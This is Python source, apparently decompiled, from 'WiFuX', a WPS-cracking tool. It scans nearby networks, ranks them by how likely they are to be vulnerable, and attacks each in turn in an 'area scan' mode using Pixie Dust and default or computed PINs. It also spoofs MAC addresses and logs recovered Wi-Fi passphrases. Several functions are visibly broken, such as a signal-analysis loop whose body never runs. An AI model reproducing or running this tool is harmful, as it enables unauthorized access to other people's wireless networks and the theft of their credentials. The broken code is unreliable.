    def _mac_change_macchanger(self, new_mac):
        try:
            which = subprocess.run(['which', 'macchanger'], capture_output=True, text=True, timeout=3)
            if which.returncode != 0:
                if self.print_debug:
                    print(f'{warn} macchanger not found — install with: pkg install macchanger')
                return False
        except Exception as e:
            if self.print_debug:
                print(f'{warn} macchanger error: {e}')
            return False
        try:
            subprocess.run(['ip', 'link', 'set', self.interface, 'down'], check=False, capture_output=True, timeout=5)
            r = subprocess.run(['macchanger', '-m', new_mac, self.interface], capture_output=True, text=True, timeout=10)
            subprocess.run(['ip', 'link', 'set', self.interface, 'up'], check=False, capture_output=True, timeout=5)
            if r.returncode == 0:
                return True
        except Exception as e:
            if self.print_debug:
                print(f'{warn} macchanger error: {e}')
            return False
        try:
            if self.print_debug:
                print(f'{warn} macchanger failed: {r.stderr.strip()}')
            return False
        except Exception as e:
            if self.print_debug:
                print(f'{warn} macchanger error: {e}')
            return False

    def _log_event(self, msg):
        if not self.log_file:
            return
        try:
            with open(self.log_file, 'a', encoding='utf-8') as lf:
                lf.write(f'[{datetime.now().strftime('%d/%m/%y %H:%M:%S')}] {msg}\n')
        except Exception:
            return

    def check_and_report_vuln(self, bssid, essid='', device_name='', model=''):
        router_db = RouterModels()
        vuln_scan = VulnerabilityScanner(self.vuln_list_file)
        weak_det = WeakAlgorithmDetector()
        vendor, matched_model = router_db.detect_router(bssid, essid, device_name, model)
        pixie_vuln = router_db.is_pixie_vulnerable(vendor) if vendor else False
        weak_wps = router_db.is_weak_wps(vendor) if vendor else False
        known_vulns = router_db.get_vulnerabilities(vendor) if vendor else []
        pixie_rating = router_db.get_pixie_dust_rating(vendor) if vendor else 'UNKNOWN'
        default_pins = router_db.get_default_pins(vendor) if vendor else []
        vuln_list_hit = vuln_scan.check_vulnerability(bssid, vendor or '')
        weak_chipset = weak_det.detect(bssid)
        if pixie_vuln and weak_wps:
            level = 'strong_chance'
            level_color = green
            level_label = 'STRONG CHANCE'
        elif pixie_vuln or weak_wps:
            level = 'worth_a_try'
            level_color = cyan
            level_label = 'WORTH A TRY'
        elif vuln_list_hit or weak_chipset:
            level = 'low_chance'
            level_color = yellow
            level_label = 'LOW CHANCE'
        else:
            level = 'non'
            level_color = red
            level_label = 'LIMITED / UNKNOWN'
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ Vulnerability Report ]───────────────┐{reset}')
        print(f'{cyan}│{reset}  Target   : {yellow}{bssid}{reset}')
        if essid:
            print(f'{cyan}│{reset}  ESSID    : {white}{essid}{reset}')
        print(f'{cyan}│{reset}  Status   : {level_color}{level_label}{reset}')
        vend_str = vendor or 'Unknown'
        print(f'{cyan}│{reset}  Vendor   : {white}{vend_str}{reset}' + (f'  ({matched_model})' if matched_model else ''))
        pix_str = green + 'YES (' + pixie_rating + ')' if pixie_vuln else red + 'No'
        print(f'{cyan}│{reset}  Pixie    : {pix_str}{reset}')
        wk_str = green + 'YES' if weak_wps else red + 'No'
        print(f'{cyan}│{reset}  Weak WPS : {wk_str}{reset}')
        vl_str = green + 'HIT' if vuln_list_hit else red + 'Not in list'
        print(f'{cyan}│{reset}  VulnList : {vl_str}{reset}')
        cs_str = yellow + weak_chipset if weak_chipset else white + 'Unknown'
        print(f'{cyan}│{reset}  Chipset  : {cs_str}{reset}')
        if known_vulns:
            print(f'{cyan}│{reset}  CVEs     : {white}{', '.join(known_vulns[:3])}{reset}')
        if default_pins:
            print(f'{cyan}│{reset}  DefPINs  : {yellow}{', '.join(default_pins[:4])}{reset}')
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')
        return level, vendor

    def cleanup(self):
        try:
            if hasattr(self, 'retsock') and self.retsock:
                self.retsock.close()
            if hasattr(self, 'wpas') and self.wpas:
                self.wpas.terminate()
            try:
                self.wpas.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.wpas.kill()
                self.wpas.wait()
            else:
                if hasattr(self, 'res_socket_file') and os.path.exists(self.res_socket_file):
                    os.remove(self.res_socket_file)
                if hasattr(self, 'tempdir') and os.path.exists(self.tempdir):
                    shutil.rmtree(self.tempdir, ignore_errors=True)
                if hasattr(self, 'tempconf') and os.path.exists(self.tempconf):
                    os.remove(self.tempconf)
        except Exception as e:
            print(f'{err} Cleanup error: {e}')
            return

    def __del__(self):
        self.cleanup()


class AdvancedNetworkRecon:
    def __init__(self, interface):
        self.interface = interface

    def analyze_signal_strength(self, scan_count=5, interval=2):
        print(f'{info} Signal analysis: scanning {scan_count} times (interval: {interval}s)…')
        ap_signals = {}
        for i in range(scan_count):
            continue
            if not current_bssid:
                continue
            ap_signals[current_bssid]['signals'].append(int(sig_match.group(1)))
            continue
            while i < scan_count - 1:
                time.sleep(interval)
                break
                if ap_signals:
                    break
                print(f'{warn} No signal data collected. Make sure "{self.interface}" is up and iwlist is available.')
                return {}
                results = {}
                for bssid, data in ap_signals.items():
                    sigs = data['signals']
                    if sigs:
                        avg = sum(sigs) / len(sigs)
                        mn = min(sigs)
                        mx = max(sigs)
                        stab = mx - mn
                        results[bssid] = {'bssid': bssid, 'essid': data['essid'], 'samples': len(sigs), 'avg_dbm': round(avg, 1), 'min_dbm': mn, 'max_dbm': mx, 'stability': stab}
                self._print_signal_report(results)
                return results

    def _print_signal_report(self, results):
        if not results:
            print(f'{warn} No results to display.')
            return
        sorted_ap = sorted(results.values(), key=(lambda x: x['avg_dbm']), reverse=True)
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ Signal Analysis Report ]─────────────┐{reset}')
        print(f'{cyan}│{reset}  {'{:<18} {:<22} {:>7} {:>7} {:>7} {:>5} {:>6}'.format('BSSID', 'ESSID', 'Avg', 'Min', 'Max', 'Samp', 'Stab')}')
        print(f'{cyan}│{reset}  ' + '────────────────────────────────────────────────────────────────────────')
        for ap in sorted_ap:
            avg = ap['avg_dbm']
            stab = ap['stability']
            if avg >= -50:
                sig_color = green
            elif avg >= -70:
                sig_color = yellow
            else:
                sig_color = red
            stab_color = green if stab <= 5 else yellow if stab <= 15 else red
            essid_disp = ap['essid'][:22] if ap['essid'] else '<Hidden>'
            print(f'{cyan}│{reset}  {ap['bssid']:<18} {essid_disp:<22} {sig_color}{avg:>7}{reset} {ap['min_dbm']:>7} {ap['max_dbm']:>7} {ap['samples']:>5} {stab_color}{stab:>6}{reset}')
        print(f'{cyan}├{reset}  Columns: Avg/Min/Max = dBm  |  Samp = samples taken  |  Stab = signal variation (dB)')
        print(f'{cyan}├{reset}  Stability: {green}stable (≤5dB){reset} | {yellow}moderate (≤15dB){reset} | {red}unstable (>15dB){reset}')
        print(f'{cyan}├{reset}  Signal  : {green}strong (≥-50){reset}  | {yellow}medium (≥-70){reset}  | {red}weak (<-70){reset}')
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')


class WiFiScanner:
    def __init__(self, interface, vuln_list=None, reverse_scan=False):
        self.interface = interface
        self.vuln_list = vuln_list
        self.reverse_scan = reverse_scan
        self.weak_detector = WeakAlgorithmDetector()
        self.router_models = RouterModels()
        reports_fname = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/stored.csv'
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                next(csvReader)
                self.stored = []
                for row in csvReader:
                    self.stored.append((row[1], row[2]))
        except FileNotFoundError:
            self.stored = []
            return

    def get_vulnerability_level(self, bssid, essid, model, device_name):
        """
Returns (level, vendor):
  'strong_chance' — model/device matches VULN_CONFIRMED list
  'worth_a_try'   — in RouterModels DB (pixie/weak WPS) but NOT in VULN_CONFIRMED
  'low_chance'    — weak chipset only (Realtek/Broadcom/Atheros/MediaTek)
  'non'           — unknown
"""

        model_lower = model.lower().strip()
        device_lower = device_name.lower().strip()
        essid_lower = essid.lower().strip()
        def _vuln_match(text, entry):
            '''True if entry and text match with word-boundary safety.'''

            if not text or not entry:
                return False
            t = text.lower()
            e = entry.lower()
            if t == e:
                return True
            idx = t.find(e)
            while idx != -1:
                end = idx + len(e)
                if end >= len(t) or not t[end].isalnum() and not t[end] in '_-':
                    return True
                idx = t.find(e, idx + 1)
            idx = e.find(t)
            while idx != -1:
                end = idx + len(t)
                if end >= len(e) or not e[end].isalnum() and not e[end] in '_-':
                    return True
                idx = e.find(t, idx + 1)
            return False

        for entry in self.router_models.VULN_CONFIRMED:
            if not entry:
                continue
            if not (_vuln_match(model_lower, entry) or _vuln_match(device_lower, entry)):
                if not _vuln_match(essid_lower, entry):
                    continue
            vendor, _ = self.router_models.detect_router(bssid, essid, device_name, model)
            return 'strong_chance', vendor
        vendor, matched_model = self.router_models.detect_router(bssid, essid, device_name, model)
        if vendor and vendor in self.router_models.MODELS:
            info = self.router_models.MODELS[vendor]
            pixie = info.get('pixie_dust', False)
            weak = info.get('weak_wps', False)
            if pixie or weak:
                return 'worth_a_try', vendor
            return 'non', vendor
        weak_vendor = self.weak_detector.detect(bssid)
        if weak_vendor:
            return 'low_chance', weak_vendor
        return ('non', None)

    def iw_scanner(self, print_list=True) -> Dict[int, dict]:
        def handle_network(line, result, networks):
            networks.append({'Security type': 'Unknown', 'WPS': False, 'WPS locked': False, 'Model': '', 'Model number': '', 'Device name': ''})
            networks[-1]['BSSID'] = result.group(1).upper()

        def handle_essid(line, result, networks):
            d = result.group(1)
            networks[-1]['ESSID'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_level(line, result, networks):
            networks[-1]['Level'] = int(float(result.group(1)))

        def handle_securityType(line, result, networks):
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                if 'Privacy' in result.group(2):
                    sec = 'WEP'
                else:
                    sec = 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':
                    sec = 'WPA2'
                elif result.group(1) == 'WPA':
                    sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':
                    sec = 'WPA/WPA2'
            elif sec == 'WPA2' and result.group(1) == 'WPA':
                sec = 'WPA/WPA2'
            networks[-1]['Security type'] = sec

        def handle_wps(line, result, networks):
            networks[-1]['WPS'] = result.group(1)

        def handle_wpsLocked(line, result, networks):
            flag = int(result.group(1), 16)
            if flag:
                networks[-1]['WPS locked'] = True

        def handle_model(line, result, networks):
            d = result.group(1)
            networks[-1]['Model'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_modelNumber(line, result, networks):
            d = result.group(1)
            networks[-1]['Model number'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_deviceName(line, result, networks):
            d = result.group(1)
            networks[-1]['Device name'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        cmd = 'iw dev {} scan'.format(self.interface)
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines = proc.stdout.splitlines()
        networks = []
        matchers = {re.compile('BSS (\\S+)( )?\\(on \\w+\\)'): handle_network, re.compile('SSID: (.*)'): handle_essid, re.compile('signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level, re.compile('(capability): (.+)'): handle_securityType, re.compile('(RSN):\\t [*] Version: (\\d+)'): handle_securityType, re.compile('(WPA):\\t [*] Version: (\\d+)'): handle_securityType, re.compile('WPS:\\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps, re.compile(' [*] AP setup locked: (0x[0-9]+)'): handle_wpsLocked, re.compile(' [*] Model: (.*)'): handle_model, re.compile(' [*] Model Number: (.*)'): handle_modelNumber, re.compile(' [*] Device name: (.*)'): handle_deviceName}
        for line in lines:
            if line.startswith('command failed:'):
                print(f'{warn} Error:', line)
                return False
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)
        networks = list(filter((lambda x: bool(x['WPS'])), networks))
        if not networks:
            return {}
        networks.sort(key=(lambda x: x['Level']), reverse=True)
        for network in networks:
            bssid = network.get('BSSID', '')
            essid = network.get('ESSID', '')
            model = network.get('Model', '')
            device_name = network.get('Device name', '')
            vuln_level, matched_vendor = self.get_vulnerability_level(bssid, essid, model, device_name)
            network['vuln_level'] = vuln_level
            network['matched_vendor'] = matched_vendor or ''
            network['weak_vendor'] = self.weak_detector.detect(bssid)
            network['router_vendor'] = matched_vendor or self.router_models.detect(essid, device_name, model)
        network_list = {i + 1: network for i, network in enumerate(networks)}
        def truncateStr(s, length, postfix='…'):
            if len(s) > length:
                k = length - len(postfix)
                s = s[:k] + postfix
            return s

        def colored(text, color=None):
            if color:
                if color == 'bright_green':
                    text = '\x1b[92m{}\x1b[00m'.format(text)
                    return text
                if color == 'magenta':
                    text = '\x1b[95m{}\x1b[00m'.format(text)
                    return text
                if color == 'orange':
                    text = '\x1b[38;5;208m{}\x1b[00m'.format(text)
                    return text
                if color == 'yellow':
                    text = '\x1b[93m{}\x1b[00m'.format(text)
                    return text
                if color == 'red':
                    text = '\x1b[91m{}\x1b[00m'.format(text)
                    return text
                return text
            return text

        if not print_list:
            return network_list
        print(tr('Tanda jaringan:', 'Network marks:') + '  {1} {0} {2} {0} {3} {0} {4} {0} {5}'.format('|', colored(tr('Peluang Tinggi', 'Strong Chance'), color='bright_green'), colored(tr('Layak Dicoba', 'Worth a Try'), color='magenta'), colored(tr('Peluang Rendah', 'Low Chance'), color='orange'), colored(tr('Tersimpan', 'Stored'), color='yellow'), colored(tr('WPS Terkunci', 'WPS Locked'), color='red')))
        print(tr('Daftar jaringan:', 'Networks list:') + '\n')
        network_list_items = list(network_list.items())
        if self.reverse_scan:
            network_list_items = network_list_items[::-1]
        for n, network in network_list_items:
            model = '{} {}'.format(network['Model'], network['Model number']).strip()
            essid_disp = truncateStr(network['ESSID'], 32)
            deviceName = truncateStr(network['Device name'], 30)
            vuln_level = network.get('vuln_level', 'non')
            vendor_tag = ''
            if network.get('matched_vendor'):
                vendor_tag = network['matched_vendor']
            elif network.get('weak_vendor'):
                vendor_tag = network['weak_vendor']
            model_disp = model if model.strip() else vendor_tag
            if vendor_tag and model.strip():
                model_disp = '{} [{}]'.format(model, vendor_tag)
            if (network['BSSID'], network['ESSID']) in self.stored:
                c = 'yellow'
            elif network['WPS locked']:
                c = 'red'
            elif vuln_level == 'strong_chance':
                c = 'bright_green'
            elif vuln_level == 'worth_a_try':
                c = 'magenta'
            elif vuln_level == 'low_chance':
                c = 'orange'
            else:
                c = None
            num_str = '{:02d}'.format(n)
            box_top = '┏━[ {} ]━[ {} ]'.format(num_str, essid_disp)
            row1 = '┣ BSSID : {}  Sec : {}  PWR : {}'.format(network['BSSID'], network['Security type'], network['Level'])
            row2 = '┣ DEV   : {}'.format(deviceName if deviceName.strip() else 'N/A')
            row3 = '┗ MOD   : {}'.format(model_disp if model_disp.strip() else 'N/A')
            if c:
                print(colored(box_top, color=c))
                print(colored(row1, color=c))
                print(colored(row2, color=c))
                print(colored(row3, color=c))
            else:
                print(box_top)
                print(row1)
                print(row2)
                print(row3)
            print()
            continue
        return network_list

    def prompt_network(self) -> str:
        while True:
            os.system('clear')
            _print_banner()
            print(f'\x1b[1;34m{'━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━'}\x1b[0m')
            networks = self.iw_scanner()
            if not networks:
                print(f'{err} No WPS networks found!')
                print(f'{warn} Turn on your hotspot if turned off!')
                print(f'{warn} Turn on wifi for some moment then turn off!')
                print(f'{warn} Turn off location if turned on!')
                for i in range(4, -1, -1):
                    sys.stdout.write(f'\r{ok} Restarting in {yellow}[{str(i + 1)}]{reset} second!')
                    sys.stdout.flush()
                    time.sleep(1)
                continue
            try:
                print('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
                networkNo = input('[\x1b[1;33m?\x1b[1;37m] ' + tr('Pilih target (Enter untuk refresh): ', 'Select target (press Enter to refresh): '))
                if networkNo.lower() not in ('r', '0', ''):
                    break
            except Exception:
                print(f'{warn} Invalid number')
        try:
            if int(networkNo) in networks.keys():
                return networks[int(networkNo)]['BSSID']
            raise IndexError
        except Exception:
            print(f'{warn} Invalid number')


class OnePassScanner:
    '''
One-Pass Area Scanner — scan once, try every WPS network intelligently,
move on. Never retries already-attacked BSSIDs (persistent across runs).

Attack order per network:
  1. Pixie Dust (thread-based timeout, Termux safe)
  2. Manufacturer default PINs (RouterModels database)
  3. WPSpin suggested PINs (MAC-based algorithms)

Usage:
  python wifux.py -i wlan0 --auto
  python wifux.py -i wlan0 --auto --auto-timeout 45
  python wifux.py -i wlan0 --auto --auto-reset   (clear attacked history)
'''

    ATTACKED_FILE = os.path.join(str(pathlib.Path.home()), '.WiFuX', 'auto_attacked.json')
    RESULTS_FILE = os.path.join(str(pathlib.Path.home()), '.WiFuX', 'auto_results.json')
    def __init__(self, interface, pixie_timeout=30, pin_timeout=15, vuln_list_file=None, verbose=False, signal_threshold=-85):
        self.interface = interface
        self.pixie_timeout = pixie_timeout
        self.pin_timeout = pin_timeout
        self.vuln_list_file = vuln_list_file
        self.verbose = verbose
        self.signal_threshold = signal_threshold
        self.router_db = RouterModels()
        self.wpsgen = WPSpin()
        self._attacked = self._load_attacked()
        self._results = self._load_results()
        self._companion = None
        os.makedirs(os.path.dirname(self.ATTACKED_FILE), exist_ok=True)

    def _load_attacked(self):
        try:
            with open(self.ATTACKED_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                if isinstance(data, dict):
                    return data
        except Exception:
            return {}
        return {}

    def _load_results(self):
        try:
            with open(self.RESULTS_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                if isinstance(data, list):
                    return data
        except Exception:
            pass
        return []

    def _save_attacked(self):
        try:
            with open(self.ATTACKED_FILE, 'w', encoding='utf-8') as f:
                json.dump(self._attacked, f, indent=2, ensure_ascii=False)
        except Exception as e:
            print(f'{warn} Could not save attacked list: {e}')
            return

    def _save_results(self):
        try:
            with open(self.RESULTS_FILE, 'w', encoding='utf-8') as f:
                json.dump(self._results, f, indent=2, ensure_ascii=False)
        except Exception as e:
            print(f'{warn} Could not save results: {e}')
            return

    def reset_attacked(self):
        '''Clear all attacked history so every network gets tried again.'''

        self._attacked = {}
        self._save_attacked()
        print(f'{ok} Attacked history cleared.')

    def _mark_attacked(self, bssid, essid, outcome):
        self._attacked[bssid.upper()] = {'essid': essid, 'outcome': outcome, 'timestamp': datetime.now().isoformat()}
        self._save_attacked()

    def _already_attacked(self, bssid):
        return bssid.upper() in self._attacked

    def _get_companion(self):
        '''Create companion once; recreate only if wpa_supplicant died.'''

        if self._companion is None:
            self._companion = Companion(self.interface, print_debug=self.verbose)
            self._companion.vuln_list_file = self.vuln_list_file
            self._companion.add_to_vuln_list = bool(self.vuln_list_file)
        return self._companion

    def _reset_companion_state(self):
        '''Reset per-connection state without killing wpa_supplicant.'''

        if self._companion:
            self._companion.pixie_creds.clear()
            self._companion.connection_status.clear()

    def _recreate_companion(self):
        '''Kill and recreate companion (used after unrecoverable errors).'''

        if self._companion:
            try:
                self._companion.cleanup()
            except Exception:
                pass
            self._companion = None

    def _run_with_timeout(self, fn, timeout):
        '''
        Run fn() in a daemon thread.
        Returns (success, timed_out).
        '''

        result = {'value': False, 'exception': None}
        completed = threading.Event()
        def worker():
            try:
                result['value'] = fn()
            except Exception as e:
                result['exception'] = e
            finally:
                completed.set()

        t = threading.Thread(target=worker, daemon=True)
        t.start()
        finished = completed.wait(timeout=timeout)
        if not finished:
            return (False, True)
        if result['exception']:
            return (False, False)
        return result['value'], False

    def _try_pixie_dust(self, bssid):
        companion = self._get_companion()
        self._reset_companion_state()
        def attack():
            return companion.single_connection(bssid=bssid, pixiemode=True, store_pin_on_fail=False)

        success, timed_out = self._run_with_timeout(attack, self.pixie_timeout)
        if timed_out:
            print(f'{warn} Pixie Dust timed out after {self.pixie_timeout}s')
            self._recreate_companion()
        return success

    def _try_default_pins(self, bssid, essid, vendor):
        '''Try manufacturer default PINs + WPSpin suggested PINs.'''

        companion = self._get_companion()
        pins = []
        seen = set()
        def add(p):
            if p and str(p) not in seen:
                pins.append(str(p))
                seen.add(str(p))

        if vendor:
            for p in self.router_db.get_default_pins(vendor):
                add(p)
        for item in self.wpsgen.getSuggested(bssid):
            add(item['pin'])
        for p in ('12345670', '00000000', '11111111', '88888888'):
            add(p)
        if not pins:
            return False
        print(f'{info} Trying {len(pins)} default/suggested PINs…')
        for i, pin in enumerate(pins, 1):
            self._reset_companion_state()
            def attack(p=pin):
                return companion.single_connection(bssid=bssid, pin=p, pixiemode=False, store_pin_on_fail=False)

            success, timed_out = self._run_with_timeout(attack, self.pin_timeout)
            if success:
                return True
            if timed_out:
                print(f'{warn} PIN {pin} timed out — skipping')
                self._recreate_companion()
                continue
            status = getattr(self._companion, 'connection_status', None)
            if status and status.status == 'WPS_FAIL':
                self._recreate_companion()
        return False

    def _prioritise(self, networks):
        '''
        Sort networks: Pixie-vulnerable first, then by signal strength.
        Skip already attacked and WPS-locked.
        '''

        scored = []
        for network in networks.values():
            bssid = network.get('BSSID', '')
            if not bssid:
                continue
            if self._already_attacked(bssid):
                continue
            if network.get('WPS locked', False):
                continue
            score = 0
            vendor, _ = self.router_db.detect_router(bssid, network.get('ESSID', ''), network.get('Device name', ''), network.get('Model', ''))
            if vendor and self.router_db.is_pixie_vulnerable(vendor):
                score += 100
            if vendor and self.router_db.is_weak_wps(vendor):
                score += 50
            score += network.get('Level', -100) + 100
            network['_auto_score'] = score
            network['_auto_vendor'] = vendor or ''
            scored.append(network)
            continue
        scored.sort(key=(lambda x: x['_auto_score']), reverse=True)
        return scored

    def run(self):
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ One-Pass Area Scanner ]──────────────┐{reset}')
        print(f'{cyan}│{reset}  {yellow}Mode      :{reset} Scan once — try all — move on')
        print(f'{cyan}│{reset}  {yellow}Pixie     :{reset} {self.pixie_timeout}s timeout per network')
        print(f'{cyan}│{reset}  {yellow}PIN       :{reset} {self.pin_timeout}s timeout per PIN attempt')
        print(f'{cyan}│{reset}  {yellow}Sig.Skip  :{reset} networks weaker than {self.signal_threshold} dBm skipped')
        print(f'{cyan}│{reset}  {yellow}History   :{reset} {len(self._attacked)} BSSIDs already tried (will skip)')
        print(f'{cyan}└────────────────────────────────────────────────────┘{reset}\n')
        vuln_list = []
        if self.vuln_list_file:
            try:
                with open(self.vuln_list_file, 'r', encoding='utf-8') as f:
                    vuln_list = f.read().splitlines()
            except FileNotFoundError:
                pass
        scanner = WiFiScanner(self.interface, vuln_list)
        networks = scanner.iw_scanner()
        if not networks:
            print(f'{err} No WPS networks found. Try again.')
            return
        targets = self._prioritise(networks)
        total = len(targets)
        skipped = len(networks) - total
        cracked = 0
        failed = 0
        print(f'{info} Found {len(networks)} WPS networks — {total} to attack, {skipped} skipped')
        if total == 0:
            print(f'{warn} All networks already attacked or locked. Use --auto-reset to retry.')
            return
        print()
        for idx, network in enumerate(targets, 1):
            bssid = network['BSSID']
            essid = network.get('ESSID', '<Hidden>')
            signal = network.get('Level', '?')
            vendor = network.get('_auto_vendor', '')
            vuln_level = network.get('vuln_level', 'non')
            rating_str = ''
            if vendor:
                rating = self.router_db.get_pixie_dust_rating(vendor)
                clr = red if rating == 'CRITICAL' else yellow if rating == 'HIGH' else cyan
                rating_str = f'  {clr}[{rating}]{reset}'
            print(f'{cyan}┌─[ {idx}/{total} ]─[ {essid} ]─────────────────────────────┐{reset}')
            print(f'{cyan}│{reset}  BSSID  : {yellow}{bssid}{reset}{rating_str}')
            print(f'{cyan}│{reset}  Signal : {signal} dBm   Vendor : {vendor or 'Unknown'}')
            print(f'{cyan}└────────────────────────────────────────────────────┘{reset}')
            live_signal = get_signal_strength(self.interface, bssid)
            if live_signal <= -100:
                live_signal = signal if isinstance(signal, int) else -100
            sig_clr = green if live_signal >= -60 else yellow if live_signal >= -75 else red
            print(f'{info} Live signal : {sig_clr}{live_signal} dBm{reset}', end='')
            if live_signal < self.signal_threshold:
                print(f'  {red}(too weak, threshold {self.signal_threshold} dBm — skipping){reset}')
                self._mark_attacked(bssid, essid, 'skipped_weak_signal')
                failed += 1
                print()
                continue
            print(f'  {green}(OK){reset}')
            success = False
            print(f'{info} [{idx}/{total}] Step 1 — Pixie Dust…')
            try:
                success = self._try_pixie_dust(bssid)
            except Exception as e:
                print(f'{warn} Pixie Dust error: {e}')
                self._recreate_companion()
            if success:
                print(f'{ok} [{idx}/{total}] ✔ CRACKED via Pixie Dust — {essid}')
                self._mark_attacked(bssid, essid, 'cracked')
                self._results.append({'bssid': bssid, 'essid': essid, 'method': 'pixie_dust', 'timestamp': datetime.now().isoformat()})
                self._save_results()
                cracked += 1
                print()
                continue
            print(f'{info} [{idx}/{total}] Step 2 — Default/Suggested PINs…')
            try:
                companion = self._get_companion()
                if companion is not None:
                    success = self._try_default_pins(bssid, essid, vendor)
            except Exception as e:
                print(f'{warn} PIN attack error: {e}')
                self._recreate_companion()
            if success:
                print(f'{ok} [{idx}/{total}] ✔ CRACKED via PIN — {essid}')
                self._mark_attacked(bssid, essid, 'cracked')
                self._results.append({'bssid': bssid, 'essid': essid, 'method': 'default_pin', 'timestamp': datetime.now().isoformat()})
                self._save_results()
                cracked += 1
                print()
                continue
            print(f'{err} [{idx}/{total}] ✗ Failed — {essid}')
            self._mark_attacked(bssid, essid, 'failed')
            failed += 1
            print()
            if not idx < total:
                continue
            time.sleep(2)
            continue
        if self._companion:
            try:
                self._companion.cleanup()
            except Exception:
                pass
            self._companion = None
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ One-Pass Summary ]───────────────────┐{reset}')
        print(f'{cyan}│{reset}  {green}Cracked  : {cracked}{reset}')
        print(f'{cyan}│{reset}  {red}Failed   : {failed}{reset}')
        print(f'{cyan}│{reset}  Skipped  : {skipped}  (already tried or locked)')
        print(f'{cyan}│{reset}  Total    : {len(networks)} networks scanned')
        if cracked:
            print(f'{cyan}│{reset}')
            print(f'{cyan}│{reset}  {green}Results saved → {self.RESULTS_FILE}{reset}')
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')
        if cracked == 0 and failed > 0:
            print(f'{info} No cracks this time. These networks are likely not Pixie Dust')
            print(f'{info} vulnerable or use non-default PINs. Try --bruteforce manually.')


def get_current_mac(iface):
    try:
        result = subprocess.run(['ip', 'link', 'show', iface], capture_output=True, text=True, timeout=5)
        match = re.search('link/ether\\s+([0-9a-f:]{17})', result.stdout)
        if match:
            return match.group(1).upper()
    except Exception as e:
        print(f'{warn} get_current_mac error: {e}')
        return

def get_signal_strength(interface, bssid):
    """
    Get real-time signal strength (dBm) for a specific BSSID.
    Returns integer dBm value, or -100 if not found / error.
    Uses 'iw dev scan' for accuracy.
    """

    try:
        result = subprocess.run(['iw', 'dev', interface, 'scan'], capture_output=True, text=True, errors='replace', timeout=20)
        lines = result.stdout.split('\n')
        found_bssid = False
        bssid_upper = bssid.upper()
        for line in lines:
            if re.search('BSS\\s+[0-9A-Fa-f:]{17}', line):
                found_bssid = bssid_upper in line.upper()
            if found_bssid and 'signal:' in line.lower():
                match = re.search('signal:\\s*([+-]?\\d+(?:\\.\\d+)?)\\s*dBm', line, re.IGNORECASE)
                if not match:
                    continue
            return int(float(match.group(1)))
    except subprocess.TimeoutExpired:
        return -100
    except Exception:
        pass
    return -100

def get_gateway():
    try:
        result = subprocess.run('ip route show | grep default', shell=True, capture_output=True, text=True, timeout=5)
        match = re.search('default via\\s+([\\d.]+)', result.stdout)
        if match:
            return match.group(1)
    except Exception:
        pass

def get_local_ip(iface):
    try:
        result = subprocess.run(['ip', 'addr', 'show', iface], capture_output=True, text=True, timeout=5)
        match = re.search('inet\\s+([\\d.]+)', result.stdout)
        if match:
            return match.group(1)
    except Exception:
        pass

def get_interface_mode(iface):
    try:
        result = subprocess.run(['iwconfig', iface], capture_output=True, text=True, timeout=5)
        if 'Monitor' in result.stdout:
            return 'Monitor'
    except Exception:
        pass
    try:
        if 'Managed' in result.stdout:
            return 'Managed'
    except Exception:
        pass

def is_interface_up(iface):
    try:
        result = subprocess.run(['ip', 'link', 'show', iface], capture_output=True, text=True, timeout=5)
        return 'UP' in result.stdout
    except Exception:
        return False

def format_result(ssid, bssid, pin, psk, signal=None, channel=None, encryption=None):
    return {'ssid': ssid, 'bssid': bssid, 'pin': pin, 'psk': psk, 'signal': signal, 'channel': channel, 'encryption': encryption, 'timestamp': datetime.now().isoformat()}

def log_result(result, log_file='crack_results.log'):
    try:
        with open(log_file, 'a', encoding='utf-8') as f:
            f.write(f'[{result.get('timestamp', datetime.now().isoformat())}] SSID: {result.get('ssid')} | BSSID: {result.get('bssid')} | PIN: {result.get('pin')} | PSK: {result.get('psk')}\n')
    except Exception as e:
        print(f'{warn} log_result error: {e}')
        return False
    return True

def print_result(result, verbose=False):
    print(f'\n{green}{'============================================================'}{reset}')
    print(f"{green}[" + tr('BERHASIL', 'SUCCESS') + f"]{reset} " + tr('PIN WPS Ditemukan!', 'WPS PIN Found!') + ' — WiFuX by GSMXTEAM')
    print(f'{green}{'============================================================'}{reset}')
    print(f'  SSID  : {cyan}{result.get('ssid', 'N/A')}{reset}')
    print(f'  BSSID : {cyan}{result.get('bssid', 'N/A')}{reset}')
    print(f'  PIN   : {yellow}{result.get('pin', 'N/A')}{reset}')
    print(f'  PSK   : {yellow}{result.get('psk', 'N/A')}{reset}')
    if verbose:
        if result.get('channel'):
            print(f'  CH    : {result['channel']}')
        if result.get('signal'):
            print(f'  Signal: {result['signal']} dBm')
        if result.get('encryption'):
            print(f'  Enc   : {result['encryption']}')
